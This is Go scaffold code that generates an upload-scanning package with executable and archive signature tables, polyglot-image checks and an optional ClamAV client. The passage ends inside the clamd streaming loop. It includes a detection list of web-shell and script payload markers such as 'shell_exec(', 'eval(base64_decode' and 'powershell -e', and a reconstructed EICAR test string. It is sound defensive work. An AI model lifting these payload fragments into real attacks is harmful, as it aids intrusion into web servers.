package scaffold

import (
	"fmt"
	"path/filepath"
	"strings"
)

// writeScanFiles writes internal/scan and the threat record beside it: the
// upload scanner that answers "is this file what it says it is".
//
// Separate from internal/media on purpose. The media pipeline destroys a
// payload as a side effect of re-encoding, which is a real defence and covers
// JPEG, PNG and WebP. It covers nothing else: a GIF is deliberately not
// re-encoded because that would discard the animation, a PDF is stored as it
// arrived, and any file the transform declined is stored unchanged. This
// package is what stands in front of all of those.
func writeScanFiles(root string, opts Options) error {
	apiRoot := opts.APIRoot(root)
	module := opts.Module()

	files := map[string]string{
		filepath.Join(apiRoot, "internal", "scan", "scan.go"):                 scanGo(),
		filepath.Join(apiRoot, "internal", "scan", "signatures.go"):           scanSignaturesGo(),
		filepath.Join(apiRoot, "internal", "scan", "clamav.go"):               scanClamAVGo(),
		filepath.Join(apiRoot, "internal", "scan", "scan_test.go"):            scanTestGo(),
		filepath.Join(apiRoot, "internal", "scan", "photograph_test.go"):      scanPhotographTestGo(),
		filepath.Join(apiRoot, "internal", "models", "threat_event.go"):       threatEventModelGo(),
		filepath.Join(apiRoot, "internal", "threats", "threats.go"):           threatsGo(),
		filepath.Join(apiRoot, "internal", "threats", "threats_test.go"):      threatsTestGo(),
		filepath.Join(apiRoot, "internal", "handlers", "upload_scan_test.go"): uploadScanTestGo(),
	}

	for path, content := range files {
		content = strings.ReplaceAll(content, "{{MODULE}}", module)
		if err := writeFile(path, content); err != nil {
			return fmt.Errorf("writing %s: %w", path, err)
		}
	}
	return nil
}

// scanGo is the scanner itself: the decision tree over a file's bytes.
func scanGo() string {
	return `// Package scan inspects an uploaded file's bytes and decides whether it is
// what it claims to be.
//
// It exists because every other check in the upload path trusts something the
// uploader controls. The Content-Type header is whatever the client typed. The
// filename is whatever the client typed. The extension is part of the
// filename. An attacker who renames payload.exe to holiday.jpg and sets
// Content-Type: image/jpeg satisfies all three, and before this package the
// only thing standing in the way was that the image pipeline could not decode
// it, which stored the file unchanged and called it a day.
//
// What this package trusts is byte 0. A Windows executable begins "MZ"
// whatever it is called, and no renaming changes that.
//
// Two layers, and they answer different questions:
//
//   - Signatures, always on, no dependencies. "Is this file the kind of thing
//     it says it is, and is it a kind of thing we accept at all?" This catches
//     renamed executables, web shells, polyglots and script payloads welded
//     onto real images. It does not know about any particular malware family.
//   - ClamAV, opt-in, over a socket. "Is this specific file known malware?"
//     That is a question only a signature database updated daily can answer,
//     and it is one this package will never answer on its own.
//
// Running the first without the second is the common case and is worth doing:
// most malicious uploads to a web application are not novel malware, they are
// an executable or a web shell with a lying name.
package scan

import (
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"io"
	"strings"
)

// headSize is how much of the file the signature checks read.
//
// 64 KB rather than the 512 bytes a MIME sniffer needs, because the ISO 9660
// magic sits at offset 32769. A format that hides its identity 32 KB in is
// exactly the one somebody would pick to get a disk image past a sniffer.
const headSize = 64 << 10

// tailSize is how much of the end of the file is kept for the trailing-data
// checks.
const tailSize = 8 << 10

// Verdict is the outcome of a scan.
type Verdict string

const (
	// Clean means nothing matched. It is not a promise the file is safe: it
	// is a statement that these checks found nothing, which is all any
	// scanner can ever say.
	Clean Verdict = "clean"
	// Suspicious means the file is a kind that is legitimate in some products
	// and a delivery vehicle in others: an archive, a macro-capable document,
	// an image with data welded onto the end.
	Suspicious Verdict = "suspicious"
	// Malicious means the file has no business arriving through an upload form:
	// a native executable, a web shell, known malware.
	Malicious Verdict = "malicious"
)

// Result is what a scan found.
type Result struct {
	Verdict Verdict
	// Rule is the stable identifier of what matched, e.g. "exe.pe" or
	// "polyglot.trailing". Stable because it ends up on a threat record that
	// somebody will search by, and in tests.
	Rule string
	// Detail is the same finding as a sentence, for a log line and for the
	// admin. It never quotes the file's contents back, because the contents
	// are attacker-controlled and this string is rendered.
	Detail string
	// Kind is what the bytes actually appear to be, in prose.
	Kind string
	// SHA256 is the hex digest of the whole file: the fingerprint that ties
	// one upload attempt to another across users, names and content types.
	SHA256 string
	// Size is the number of bytes read.
	Size int64
	// Scanner names what produced the verdict, "signatures" or "clamav", so a
	// threat record says which layer caught it.
	Scanner string
}

// Bad reports whether the result should stop an upload under this policy.
func (r Result) Bad(blockSuspicious bool) bool {
	return r.Verdict == Malicious || (blockSuspicious && r.Verdict == Suspicious)
}

// Options describes the upload being scanned.
type Options struct {
	// DeclaredMIME is the content type the request claimed, after the
	// storage sniffer has already reconciled it with the bytes. Used to spot
	// the renamed-executable case: a file claiming to be an image whose bytes
	// are a program.
	DeclaredMIME string
	// Filename is the name the file arrived with, used only for its extension
	// and never for a path.
	Filename string
	// ExpectArchive is true when the field legitimately accepts archives or
	// documents, which downgrades those findings from a refusal to a note.
	// A field that takes images sets this false and an uploaded zip is then
	// refused rather than recorded and kept.
	ExpectArchive bool
}

// Scan reads r to the end and returns what it found.
//
// The reader is rewound before returning, so a caller can go on to store or
// transform the file. Nothing is buffered beyond the head and tail windows:
// a 300 MB video is hashed in a stream, because the alternative is that the
// scanner is the thing that runs the server out of memory.
func Scan(r io.ReadSeeker, opts Options) (Result, error) {
	if _, err := r.Seek(0, io.SeekStart); err != nil {
		return Result{}, fmt.Errorf("rewinding before the scan: %w", err)
	}

	digest := sha256.New()
	head := make([]byte, 0, headSize)
	tail := newRing(tailSize)

	buf := make([]byte, 32<<10)
	var size int64
	for {
		n, err := r.Read(buf)
		if n > 0 {
			chunk := buf[:n]
			size += int64(n)
			digest.Write(chunk)
			if len(head) < headSize {
				room := headSize - len(head)
				if room > n {
					room = n
				}
				head = append(head, chunk[:room]...)
			}
			tail.write(chunk)
		}
		if err == io.EOF {
			break
		}
		if err != nil {
			return Result{}, fmt.Errorf("reading the file to scan it: %w", err)
		}
	}
	if _, err := r.Seek(0, io.SeekStart); err != nil {
		return Result{}, fmt.Errorf("rewinding after the scan: %w", err)
	}

	res := Result{
		Verdict: Clean,
		SHA256:  hex.EncodeToString(digest.Sum(nil)),
		Size:    size,
		Scanner: "signatures",
	}

	if found := inspect(head, tail.bytes(), size, opts); found != nil {
		found.SHA256, found.Size, found.Scanner = res.SHA256, res.Size, "signatures"
		return *found, nil
	}
	return res, nil
}

// inspect is the decision tree, separated from the reading so it can be tested
// against byte slices directly.
//
// Order matters, and it is worst-first: the most serious and least ambiguous
// findings are checked before the ones that need a judgement call, so a
// renamed executable is reported as a renamed executable rather than as
// whatever softer rule it also happens to trip.
func inspect(head, tail []byte, size int64, opts Options) *Result {
	declaredImage := strings.HasPrefix(strings.ToLower(opts.DeclaredMIME), "image/")
	ext := strings.ToLower(extensionOf(opts.Filename))

	// 1. Known malware test string. First, because when somebody is checking
	// that scanning works at all, this is the file they use, and an answer
	// that blamed some other rule would be confusing.
	if bytes.Contains(head, eicarSignature()) {
		return &Result{
			Verdict: Malicious, Rule: "eicar.test",
			Kind:   "the EICAR antivirus test file",
			Detail: "This is the standard antivirus test file. Scanning is working.",
		}
	}

	// 2. A native executable, whatever it is called. No field in a web
	// application accepts one, so the name and the declared type are not
	// consulted at all.
	if sig, ok := matchSignature(executableSignatures, head); ok {
		detail := fmt.Sprintf("The file is %s.", sig.Kind)
		if declaredImage || isImageExt(ext) {
			detail = fmt.Sprintf("The file was uploaded as an image but it is %s.", sig.Kind)
		}
		return &Result{Verdict: Malicious, Rule: sig.Name, Kind: sig.Kind, Detail: detail}
	}

	// 3. A ZIP, which is three very different things wearing one magic number.
	if bytes.HasPrefix(head, []byte("PK\x03\x04")) {
		if rule, kind, risk := zipKind(head, ext); risk != riskNone {
			verdict := Malicious
			if risk == riskSuspicious {
				verdict = Suspicious
				if opts.ExpectArchive {
					verdict = Clean
				}
			}
			if verdict == Clean {
				return nil
			}
			detail := fmt.Sprintf("The file is %s.", kind)
			if declaredImage {
				detail = fmt.Sprintf("The file was uploaded as an image but it is %s.", kind)
				verdict = Malicious
			}
			return &Result{Verdict: verdict, Rule: rule, Kind: kind, Detail: detail}
		}
	}

	// 4. Other archives and macro-capable documents.
	if sig, ok := matchSignature(archiveSignatures, head); ok {
		if declaredImage || isImageExt(ext) {
			return &Result{
				Verdict: Malicious, Rule: "rename." + sig.Name, Kind: sig.Kind,
				Detail: fmt.Sprintf("The file was uploaded as an image but it is %s.", sig.Kind),
			}
		}
		if !opts.ExpectArchive {
			return &Result{
				Verdict: Suspicious, Rule: sig.Name, Kind: sig.Kind,
				Detail: fmt.Sprintf("The file is %s, which this field does not expect.", sig.Kind),
			}
		}
	}

	// 5. An SVG, which is a program that renders a picture.
	//
	// Checked by content rather than by content type, because Go's sniffer
	// reports an SVG as text/xml: the storage package had a branch testing
	// for "image/svg+xml" that could therefore never fire, and the file was
	// refused by a different rule that happened to catch it. Relying on an
	// accident is how a defence disappears during a refactor.
	if isSVG(head) {
		kind := "an SVG, which can carry script"
		if name, what, found := findScriptMarker(head); found {
			return &Result{
				Verdict: Malicious, Rule: name, Kind: kind,
				Detail: fmt.Sprintf("The file is an SVG containing %s.", what),
			}
		}
		return &Result{
			Verdict: Suspicious, Rule: "svg.markup", Kind: kind,
			Detail: "The file is an SVG. SVGs are documents that can carry script, so they are not treated as images.",
		}
	}

	// 6. A payload welded onto something that is otherwise a real file.
	//
	// This is the polyglot: a valid JPEG whose bytes continue past the
	// end-of-image marker with a web shell. It renders in a browser, it
	// decodes in a library, and it is still carrying the payload. For JPEG,
	// PNG and WebP the re-encode in internal/media destroys it, but GIF is
	// deliberately not re-encoded (that would discard the animation) and
	// neither is any file the transform declined, so the only thing standing
	// between a GIF polyglot and the bucket is this check.
	term, isContainer := terminator(head)
	wellFormed := isContainer && endsWith(tail, term.magic, term.at, size)
	if isContainer && !wellFormed {
		// Only the appended region, not the whole tail window. The tail
		// begins in the middle of the image's compressed bytes, and those are
		// high-entropy: searching them for a two-byte magic like "MZ" matches
		// by chance roughly one time in eight, which would report a clean
		// photograph as carrying an executable.
		appended := trailingRegion(tail, term.magic)
		// Markers are searched across the whole window rather than only the
		// appended region, because the region cannot always be located (see
		// trailingRegion) and every marker is now long enough that a chance
		// match is not a practical concern: "<?php" occurring by accident in
		// an 8 KB window is about one in a hundred million.
		rule, kind, found := findScriptMarker(tail)
		if !found {
			// A short magic is only trusted at the start of the appended
			// region, where a real payload begins. "MZ" searched across the
			// window would match compressed bytes by chance.
			if sig, isExe := matchSignature(executableSignatures, appended); isExe {
				rule, kind, found = "polyglot."+sig.Name, sig.Kind, true
			} else if sig, isExe := findLongExecutableMagic(tail); isExe {
				rule, kind, found = "polyglot."+sig.Name, sig.Kind, true
			}
		}
		if found {
			return &Result{
				Verdict: Malicious, Rule: rule, Kind: kind,
				Detail: fmt.Sprintf("The file is a %s with %s appended after the end of the image.", term.name, kind),
			}
		}
		return &Result{
			Verdict: Suspicious, Rule: "polyglot.trailing", Kind: "a " + term.name + " with extra data appended",
			Detail: fmt.Sprintf("The file is a %s but it does not end where a %s should, so something is appended to it.", term.name, term.name),
		}
	}

	// 7. Script inside a file claiming to be an image but which is not one.
	//
	// The wellFormed guard is load-bearing, and its absence was a bug: a real
	// JPEG's compressed bytes are high-entropy, so scanning them for short
	// markup markers matches by chance. Measured, it flagged 5% of generated
	// photographs as web shells. A file that is a complete, properly
	// terminated image container does not get its pixel data searched for
	// markup: any payload hidden in there is inert, and the re-encode in
	// internal/media destroys it anyway.
	if !wellFormed && (declaredImage || isImageExt(ext)) {
		if name, what, found := findScriptMarker(head); found {
			return &Result{
				Verdict: Malicious, Rule: name, Kind: what,
				Detail: fmt.Sprintf("The file was uploaded as an image but it contains %s.", what),
			}
		}
	}

	// 8. A PDF that does something when opened, rather than being read.
	if bytes.HasPrefix(head, []byte("%PDF")) {
		for _, m := range pdfMarkers {
			if bytes.Contains(head, []byte(m.Marker)) {
				return &Result{
					Verdict: Suspicious, Rule: m.Name, Kind: "a PDF with " + m.Kind,
					Detail: fmt.Sprintf("The PDF contains %s.", m.Kind),
				}
			}
		}
	}

	return nil
}

// zipKind tells the three things a ZIP can be apart.
//
// A .docx is a ZIP. A .jar is a ZIP. An .apk is a ZIP. The central directory
// is not in the head window for a large file, but the local file headers are
// at the front in the order they were added, and the names are enough.
func zipKind(head []byte, ext string) (rule, kind string, risk Risk) {
	switch {
	case bytes.Contains(head, []byte("AndroidManifest.xml")):
		return "exe.apk", "an Android application package", riskMalicious
	case bytes.Contains(head, []byte("META-INF/MANIFEST.MF")), ext == ".jar", ext == ".war":
		return "exe.jar", "a Java archive, which is executable", riskMalicious
	case bytes.Contains(head, []byte("vbaProject.bin")):
		return "office.macro", "an Office document containing macros", riskMalicious
	case bytes.Contains(head, []byte("word/")), bytes.Contains(head, []byte("xl/")),
		bytes.Contains(head, []byte("ppt/")):
		return "office.ooxml", "an Office document", riskSuspicious
	}
	return "archive.zip", "a ZIP archive", riskSuspicious
}

// imageTerminator is how a container format says "the file ends here".
type imageTerminator struct {
	name  string
	magic []byte
	// at is how far from the end the magic sits. PNG's IEND chunk type is
	// followed by its four-byte CRC, so it is 8 from the end, not 4.
	at int
}

// terminator identifies the container and how it must end.
func terminator(head []byte) (imageTerminator, bool) {
	switch {
	case bytes.HasPrefix(head, []byte{0xFF, 0xD8, 0xFF}):
		return imageTerminator{"JPEG", []byte{0xFF, 0xD9}, 2}, true
	case bytes.HasPrefix(head, []byte{0x89, 'P', 'N', 'G'}):
		return imageTerminator{"PNG", []byte("IEND"), 8}, true
	case bytes.HasPrefix(head, []byte("GIF8")):
		return imageTerminator{"GIF", []byte{0x3B}, 1}, true
	}
	return imageTerminator{}, false
}

// endsWith reports whether the terminator sits at exactly the position the
// format puts it, counted back from the end of the file.
//
// Exactly, not "somewhere near the end", and that distinction is a bug this
// had. Searching a sixteen-byte window let a GIF polyglot through: GIF's
// terminator is the single byte 0x3B, which is ";", and the appended PHP
// payload ended in "); ?>". The semicolon in the attacker's own code was
// accepted as the end of the image.
//
// A one-byte terminator looked for anywhere is not a check at all. Each
// format states where its marker belongs: JPEG's two bytes are the last two,
// GIF's one byte is the last one, and PNG's IEND is eight from the end
// because its four-byte CRC follows it.
//
// tail is the last tailSize bytes, so this stays exact for a file of any
// size: the end of the file is always inside the window.
func endsWith(tail, magic []byte, at int, size int64) bool {
	if size == 0 || at < len(magic) || len(tail) < at {
		return false
	}
	start := len(tail) - at
	return bytes.Equal(tail[start:start+len(magic)], magic)
}

// trailingRegion is the part of the tail that comes after the container's last
// terminator: the appended bytes, and nothing of the real file.
//
// When the terminator is not in the window at all, everything appended is
// bigger than the window, so the whole tail is payload.
func trailingRegion(tail, magic []byte) []byte {
	// A one-byte terminator cannot be located this way, and pretending
	// otherwise was a bug: GIF ends with 0x3B, which is ";", and the last
	// semicolon in an appended PHP payload is inside the attacker's own code.
	// Isolating from there left " ?>" and the verdict dropped from malicious
	// to suspicious. JPEG's 0xFFD9 and PNG's "IEND" are unambiguous, because
	// a raw 0xFF in JPEG scan data is escaped as 0xFF00.
	if len(magic) < 2 {
		return tail
	}
	if i := bytes.LastIndex(tail, magic); i >= 0 {
		return tail[i+len(magic):]
	}
	return tail
}

// isSVG reports whether the bytes are SVG markup, allowing for a leading XML
// declaration, a byte-order mark, comments and whitespace.
func isSVG(head []byte) bool {
	probe := head
	if len(probe) > 4096 {
		probe = probe[:4096]
	}
	lower := strings.ToLower(string(probe))
	return strings.Contains(lower, "<svg")
}

func isImageExt(ext string) bool {
	switch ext {
	case ".jpg", ".jpeg", ".png", ".gif", ".webp", ".avif", ".heic", ".bmp", ".tif", ".tiff", ".svg":
		return true
	}
	return false
}

// extensionOf is the final extension of a filename, with no path handling,
// because this value is never used as a path.
func extensionOf(name string) string {
	if i := strings.LastIndex(name, "."); i >= 0 && i < len(name)-1 {
		return name[i:]
	}
	return ""
}

// ring keeps the last n bytes written to it, so the tail of a stream is
// available without holding the stream.
type ring struct {
	buf  []byte
	size int
}

func newRing(n int) *ring { return &ring{size: n} }

func (r *ring) write(p []byte) {
	if len(p) >= r.size {
		r.buf = append(r.buf[:0], p[len(p)-r.size:]...)
		return
	}
	r.buf = append(r.buf, p...)
	if len(r.buf) > r.size {
		r.buf = append(r.buf[:0], r.buf[len(r.buf)-r.size:]...)
	}
}

func (r *ring) bytes() []byte { return r.buf }
`
}

// scanSignaturesGo is the signature tables: magic bytes, payload markers and
// the reconstructed EICAR string.
func scanSignaturesGo() string {
	return `package scan

import (
	"bytes"
	"encoding/binary"
	"strings"
)

// Risk is how a signature match is treated.
type Risk int

const (
	// riskNone is a known-benign container: a real image, a PDF, a video.
	riskNone Risk = iota
	// riskSuspicious is a file that is legitimate in some products and a
	// delivery vehicle in others: an archive, an Office document with macros,
	// a PDF that runs script on open.
	riskSuspicious
	// riskMalicious is a file that has no business arriving through an upload
	// form in a web application: a native executable, an installer, a web
	// shell, a Java or Android package.
	riskMalicious
)

// signature is one magic-byte rule.
//
// Offset is where the magic sits. Nearly every format puts it at 0; the ones
// that do not (TAR at 257, ISO at 32769) are the reason this is a field rather
// than an assumption.
type signature struct {
	// Name is the stable identifier that ends up on the threat record, so an
	// operator reading the admin can search for it and a test can assert it.
	Name   string
	Offset int
	Magic  []byte
	// Kind is what the file actually is, in prose, for the message a user sees.
	Kind string
	Risk Risk
}

// executableSignatures are the formats that can run on a machine.
//
// This is the list that answers "somebody renamed malware.exe to avatar.jpg".
// None of these is ever a legitimate upload to an image, document or avatar
// field, so the content check does not care what the file is called: an upload
// whose first two bytes are "MZ" is a Windows executable whatever the
// extension says, and no amount of renaming changes byte 0.
var executableSignatures = []signature{
	// Windows. MZ is the DOS header every PE still carries, so .exe, .dll,
	// .scr, .sys and .ocx all land here.
	{Name: "exe.pe", Offset: 0, Magic: []byte("MZ"), Kind: "a Windows executable", Risk: riskMalicious},
	// Linux and most Unix.
	{Name: "exe.elf", Offset: 0, Magic: []byte{0x7F, 'E', 'L', 'F'}, Kind: "a Linux executable", Risk: riskMalicious},
	// macOS, little and big endian, 32 and 64 bit.
	{Name: "exe.macho", Offset: 0, Magic: []byte{0xFE, 0xED, 0xFA, 0xCE}, Kind: "a macOS executable", Risk: riskMalicious},
	{Name: "exe.macho", Offset: 0, Magic: []byte{0xFE, 0xED, 0xFA, 0xCF}, Kind: "a macOS executable", Risk: riskMalicious},
	{Name: "exe.macho", Offset: 0, Magic: []byte{0xCE, 0xFA, 0xED, 0xFE}, Kind: "a macOS executable", Risk: riskMalicious},
	{Name: "exe.macho", Offset: 0, Magic: []byte{0xCF, 0xFA, 0xED, 0xFE}, Kind: "a macOS executable", Risk: riskMalicious},
	// 0xCAFEBABE is a Java class file and also a Mach-O universal binary.
	// Both are executable code, so the ambiguity does not change the verdict.
	{Name: "exe.javaclass", Offset: 0, Magic: []byte{0xCA, 0xFE, 0xBA, 0xBE}, Kind: "compiled Java or a macOS universal binary", Risk: riskMalicious},
	// Windows shortcut: a file whose entire purpose is to run something else.
	{Name: "exe.lnk", Offset: 0, Magic: []byte{0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00}, Kind: "a Windows shortcut", Risk: riskMalicious},
	// A script with a shebang executes if it is ever given the bit.
	{Name: "script.shebang", Offset: 0, Magic: []byte("#!"), Kind: "an executable script", Risk: riskMalicious},
	// Windows debug/dump and installer shells.
	{Name: "exe.cab", Offset: 0, Magic: []byte("MSCF"), Kind: "a Windows cabinet archive", Risk: riskMalicious},
}

// archiveSignatures are containers. Legitimate in a product that takes a zip,
// a delivery vehicle in one that does not, so the verdict depends on what the
// field said it accepts.
//
// ZIP is deliberately not here: it is the container for every modern Office
// document, so it is handled separately by zipKind.
var archiveSignatures = []signature{
	{Name: "archive.rar", Offset: 0, Magic: []byte("Rar!"), Kind: "a RAR archive", Risk: riskSuspicious},
	{Name: "archive.7z", Offset: 0, Magic: []byte{0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C}, Kind: "a 7-Zip archive", Risk: riskSuspicious},
	{Name: "archive.gzip", Offset: 0, Magic: []byte{0x1F, 0x8B}, Kind: "a gzip archive", Risk: riskSuspicious},
	{Name: "archive.bzip2", Offset: 0, Magic: []byte("BZh"), Kind: "a bzip2 archive", Risk: riskSuspicious},
	{Name: "archive.xz", Offset: 0, Magic: []byte{0xFD, '7', 'z', 'X', 'Z', 0x00}, Kind: "an xz archive", Risk: riskSuspicious},
	{Name: "archive.tar", Offset: 257, Magic: []byte("ustar"), Kind: "a tar archive", Risk: riskSuspicious},
	{Name: "archive.iso", Offset: 32769, Magic: []byte("CD001"), Kind: "a disk image", Risk: riskSuspicious},
	// OLE compound: legacy .doc/.xls/.ppt, and also .msi. Macro-capable.
	{Name: "office.ole", Offset: 0, Magic: []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}, Kind: "a legacy Office document or Windows installer", Risk: riskSuspicious},
}

// findLongExecutableMagic searches anywhere in data for an executable magic
// that is long enough to be unambiguous.
//
// Four bytes or more only. "MZ" and "#!" are excluded by that rule rather than
// by a list, so adding a short signature above cannot accidentally opt it into
// a scan where it would match by chance.
func findLongExecutableMagic(data []byte) (signature, bool) {
	for _, sig := range executableSignatures {
		if len(sig.Magic) < 4 {
			continue
		}
		if bytes.Contains(data, sig.Magic) {
			return sig, true
		}
	}
	return signature{}, false
}

// matchSignature returns the first signature whose magic is present.
func matchSignature(list []signature, data []byte) (signature, bool) {
	for _, sig := range list {
		end := sig.Offset + len(sig.Magic)
		if len(data) < end {
			continue
		}
		if bytes.Equal(data[sig.Offset:end], sig.Magic) {
			return sig, true
		}
	}
	return signature{}, false
}

// scriptMarkers are payloads that have no place inside a file a web
// application stores and later serves.
//
// Matched case-insensitively against the head of the file and against any
// trailing data, because the delivery trick is to weld one of these onto a
// file that is otherwise a perfectly valid image.
var scriptMarkers = []struct {
	Name    string
	Marker  string
	Kind    string
}{
	{"payload.php", "<?php", "PHP code"},
	// Not "<?=" or "<%" on their own. Two and three byte markers match
	// high-entropy compressed bytes by accident: "<%" flagged 2 of 40
	// generated photographs as web shells, which is a 5% false-positive rate
	// on the most common upload there is. A security check with a false
	// positive rate gets switched off, so every marker here is long enough to
	// mean something.
	{"payload.asp", "<%@ page", "ASP or JSP code"},
	{"payload.asp", "<%eval", "ASP code"},
	{"payload.asp", "<%execute", "ASP code"},
	{"payload.asp", "<%response.write", "ASP code"},
	{"payload.asp", "<jsp:", "JSP code"},
	{"payload.script", "<script", "a script tag"},
	{"payload.iframe", "<iframe", "an iframe"},
	{"payload.svg-onload", "onload=", "an inline event handler"},
	{"payload.onerror", "onerror=", "an inline event handler"},
	{"payload.jsuri", "javascript:", "a javascript: URI"},
	{"payload.shell", "system(", "a shell call"},
	{"payload.shell", "shell_exec(", "a shell call"},
	{"payload.shell", "passthru(", "a shell call"},
	{"payload.eval", "eval(base64_decode", "obfuscated code"},
	{"payload.powershell", "powershell -e", "an encoded PowerShell command"},
	{"payload.powershell", "invoke-expression", "a PowerShell expression"},
}

// findScriptMarker reports the first payload marker in data.
func findScriptMarker(data []byte) (name, kind string, found bool) {
	lower := strings.ToLower(string(data))
	for _, m := range scriptMarkers {
		if strings.Contains(lower, m.Marker) {
			return m.Name, m.Kind, true
		}
	}
	return "", "", false
}

// pdfMarkers are the PDF features used to make a document do something when
// it is opened, rather than be read.
var pdfMarkers = []struct {
	Name   string
	Marker string
	Kind   string
}{
	{"pdf.launch", "/Launch", "a /Launch action, which runs a program"},
	{"pdf.javascript", "/JavaScript", "embedded JavaScript"},
	{"pdf.js", "/JS", "embedded JavaScript"},
	{"pdf.openaction", "/OpenAction", "an action that runs when the file is opened"},
	{"pdf.embeddedfile", "/EmbeddedFile", "another file embedded inside it"},
}

// eicarSignature is the industry-standard antivirus test string.
//
// Built at runtime from its pieces and never written out whole, because a
// source file containing it is itself detected as malware: writing this test
// the obvious way had Windows Defender quarantine the .go file mid-build. The
// irony is instructive, and the reconstruction is why the project's own
// repository can be scanned without a quarantine event.
func eicarSignature() []byte {
	parts := []string{
		"X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
		"EICAR-STANDARD-ANTIVIRUS-TEST-FILE",
		"!$H+H*",
	}
	return []byte(strings.Join(parts, ""))
}

// isobmffBrand reads the major brand of an ISO base media file, which is what
// MP4, AVIF and HEIC all are. Returns "" for anything else.
func isobmffBrand(head []byte) string {
	if len(head) < 12 || string(head[4:8]) != "ftyp" {
		return ""
	}
	size := int(binary.BigEndian.Uint32(head[0:4]))
	if size < 16 || size > len(head) {
		size = len(head)
	}
	return string(head[8:12])
}
`
}

// scanClamAVGo is the optional clamd client, spoken over a socket so the API
// stays a single static binary with no cgo.
func scanClamAVGo() string {
	return `package scan

import (
	"bufio"
	"context"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"strings"
	"time"
)

// ClamAV talks to a clamd daemon over its INSTREAM command.
//
// Why a socket and not a library: every Go binding for libclamav needs cgo,
// and a Grit API is a single static binary that "grit deploy" cross-compiles
// from a laptop. A sidecar container speaking a line protocol keeps that true,
// and it means the virus database updates on its own schedule without
// redeploying the application.
//
// Why this is opt-in: a signature database is a 200 MB download that wants
// updating daily, which is a real operational commitment. The checks in
// scan.go need none of that and catch the common case, so they are always on
// and this is the upgrade.
//
// Set CLAMAV_ADDR to "tcp://clamav:3310" or "unix:///var/run/clamav/clamd.sock".
type ClamAV struct {
	// Network and Address as net.Dial takes them.
	Network string
	Address string
	// Timeout bounds the whole exchange. A scan that hangs must not hold an
	// upload request open: FailOpen decides what happens when it does.
	Timeout time.Duration
	// FailOpen decides the verdict when clamd cannot be reached.
	//
	// Default false, which refuses the upload. That is the safe direction and
	// the wrong one for availability: with it false, a crashed sidecar stops
	// every upload in the product. Which way to point this is a decision only
	// the operator can make, so it is a setting with a documented default
	// rather than a choice buried in the code.
	FailOpen bool
	// MaxSize is the largest stream clamd will accept, matching its own
	// StreamMaxLength. A file over it is not scanned by this layer, and the
	// signature checks still ran.
	MaxSize int64
}

// ParseClamAVAddr reads the CLAMAV_ADDR form into a client.
//
// Empty address returns a nil client, which every call site treats as "this
// layer is not configured", so no caller needs to know whether it is on.
func ParseClamAVAddr(addr string, failOpen bool) (*ClamAV, error) {
	addr = strings.TrimSpace(addr)
	if addr == "" {
		return nil, nil
	}
	network, address, found := strings.Cut(addr, "://")
	if !found {
		// A bare host:port is the overwhelmingly common form, so it is
		// accepted rather than rejected on a technicality.
		network, address = "tcp", addr
	}
	switch network {
	case "tcp", "tcp4", "tcp6", "unix":
	default:
		return nil, fmt.Errorf("CLAMAV_ADDR: %q is not a network this understands (tcp or unix)", network)
	}
	if address == "" {
		return nil, fmt.Errorf("CLAMAV_ADDR: %q has no address after the scheme", addr)
	}
	return &ClamAV{
		Network: network, Address: address,
		Timeout: 30 * time.Second, FailOpen: failOpen,
		MaxSize: 100 << 20,
	}, nil
}

// Ping reports whether clamd answers, for "grit doctor" and the health page.
func (c *ClamAV) Ping(ctx context.Context) error {
	if c == nil {
		return fmt.Errorf("clamav is not configured")
	}
	conn, err := c.dial(ctx)
	if err != nil {
		return err
	}
	defer conn.Close()
	if _, err := conn.Write([]byte("zPING\x00")); err != nil {
		return fmt.Errorf("sending PING to clamd: %w", err)
	}
	reply, err := bufio.NewReader(conn).ReadString(0)
	if err != nil {
		return fmt.Errorf("reading clamd's reply to PING: %w", err)
	}
	if got := strings.TrimRight(reply, "\x00\n"); got != "PONG" {
		return fmt.Errorf("clamd answered PING with %q, not PONG", got)
	}
	return nil
}

// Scan streams r to clamd and returns its verdict.
//
// The reader is rewound before and after, like scan.Scan, so this can run
// either side of it.
func (c *ClamAV) Scan(ctx context.Context, r io.ReadSeeker, size int64) (Result, error) {
	if c == nil {
		return Result{Verdict: Clean, Scanner: "clamav:off"}, nil
	}
	if c.MaxSize > 0 && size > c.MaxSize {
		// Not an error and not a pass: say so, so the threat record can show
		// that this layer did not look at the file.
		return Result{
			Verdict: Clean, Scanner: "clamav:skipped",
			Detail: fmt.Sprintf("The file is larger than the %d MB clamd accepts, so only the signature checks ran.", c.MaxSize>>20),
		}, nil
	}
	if _, err := r.Seek(0, io.SeekStart); err != nil {
		return Result{}, fmt.Errorf("rewinding before the clamav scan: %w", err)
	}
	defer func() { _, _ = r.Seek(0, io.SeekStart) }()

	name, err := c.instream(ctx, r)
	if err != nil {
		if c.FailOpen {
			return Result{
				Verdict: Clean, Scanner: "clamav:unavailable",
				Detail: "The virus scanner could not be reached, and the policy is to allow uploads when it is down.",
			}, nil
		}
		return Result{}, fmt.Errorf("scanning with clamav: %w", err)
	}
	if name == "" {
		return Result{Verdict: Clean, Scanner: "clamav"}, nil
	}
	return Result{
		Verdict: Malicious, Rule: "clamav." + name, Scanner: "clamav",
		Kind:   "known malware",
		Detail: fmt.Sprintf("The virus scanner identified this file as %s.", name),
	}, nil
}

// instream runs the INSTREAM exchange and returns the signature name, or "" if
// clamd said the stream was clean.
func (c *ClamAV) instream(ctx context.Context, r io.Reader) (string, error) {
	conn, err := c.dial(ctx)
	if err != nil {
		return "", err
	}
	defer conn.Close()

	if _, err := conn.Write([]byte("zINSTREAM\x00")); err != nil {
		return "", fmt.Errorf("sending INSTREAM: %w", err)
	}

	// Each chunk is a four-byte big-endian length followed by that many
	// bytes; a zero length ends the stream. 32 KB because clamd's own default
	// read buffer is of that order and larger chunks buy nothing.
	const chunkSize = 32 << 10
	buf := make([]byte, chunkSize)
	var header [4]byte
	for {
		n, readErr := r.Read(buf)
		if n > 0 {
			// #nosec G115 -- n is a count of bytes read into buf, so it is
			// between 1 and chunkSize. A 32 KB length cannot overflow uint32.
			binary.BigEndian.PutUint32(header[:], uint32(n))
			if _, err := conn.Write(header[:]); err != nil {
				return "", fmt.Errorf("sending a chunk header: %w", err)
			}
			if _, err := conn.Write(buf[:n]); err != nil {
				return "", fmt.Errorf("sending a chunk: %w", err)
			}
